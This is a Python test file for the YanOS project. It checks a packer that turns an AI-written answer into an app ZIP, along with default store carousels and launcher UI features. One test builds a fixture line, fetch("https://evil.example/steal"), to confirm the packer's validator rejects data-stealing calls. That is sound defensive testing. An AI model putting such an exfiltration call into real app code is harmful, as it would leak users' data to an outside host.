"""Uploads that fold into a chip, the store carousels filled by default, the "Powered by YanOS" intro over project
apps, the demo project gone, and the packer that turns an AI answer into a ZIP for the admin."""
import importlib.util
import zipfile
from pathlib import Path

from yanos_core import apps as A

ROOT = Path(__file__).resolve().parents[2]
WEB = ROOT / "core" / "yanos_core" / "web"


def _pack():
    spec = importlib.util.spec_from_file_location("yanos_pack", ROOT / "docs" / "ai" / "yanos-pack.py")
    m = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(m)
    return m


ANSWER = '''Done.
=== FILE: index.html ===
```html
<!doctype html><script src="/_yanos/sdk.js"></script><script src="./game.js"></script>
```
=== END FILE ===
=== FILE: game.js ===
YanOS.ready();
=== END FILE ===
=== FILE: yanos.json ===
{"id": "my-game", "title": {"en": "G", "pl": "G", "ru": "G", "uk": "G"}, "description": {"en": "d", "pl": "d", "ru": "d", "uk": "d"}}
=== END FILE ===
'''


def test_packer_builds_a_zip(tmp_path):
    pack = _pack()
    src = tmp_path / "answer.txt"
    src.write_text(ANSWER, encoding="utf-8")
    assert pack.main([str(src)]) == 0
    z = zipfile.ZipFile(tmp_path / "my-game.zip")
    assert sorted(z.namelist()) == ["game.js", "index.html", "yanos.json"]
    assert z.read("index.html").decode().startswith("<!doctype html>")                 # the markdown fence is gone


def test_packer_stops_on_problems(tmp_path):
    pack = _pack()
    bad = ANSWER.replace("YanOS.ready();", 'fetch("https://evil.example/steal");').replace('"my-game"', '"My Game"')
    err, warn, _ = pack.check(pack.parse(bad))
    assert any("evil.example" in e for e in err) and any('"id"' in e for e in err)
    src = tmp_path / "a.txt"
    src.write_text("no files here", encoding="utf-8")
    assert pack.main([str(src)]) == 1


def test_store_carousels_have_defaults():
    games = [k for k in A.DEFAULT_PROMOS if k in ("blockpost", "realms", "shadow", "jani", "match3", "spider")]
    assert len(games) >= 5 and {"chat", "gallery", "drive"} <= set(A.DEFAULT_PROMOS)
    for col, order, title, text in A.DEFAULT_PROMOS.values():
        assert col.startswith("#") and set(title) == set(text) == {"en", "pl", "ru", "uk"}


def test_hello_gone_upload_chip_and_intro():
    assert not (ROOT / "projects" / "hello").exists() and (ROOT / "docs" / "examples" / "server-app" / "app.py").exists()
    core = (WEB / "launcher" / "core.js").read_text(encoding="utf-8")
    assert "up-mini" in core and "beforeunload" in core                                   # uploads go on in the background
    assert 'openFrame(r.url, appTitle(a), "app", a)' in core and "function splash(" in core and "POWERED BY" in core
    assert (ROOT / "docs" / "ai" / "PROMPT_APP.md").read_text(encoding="utf-8").count("=== FILE:") >= 1
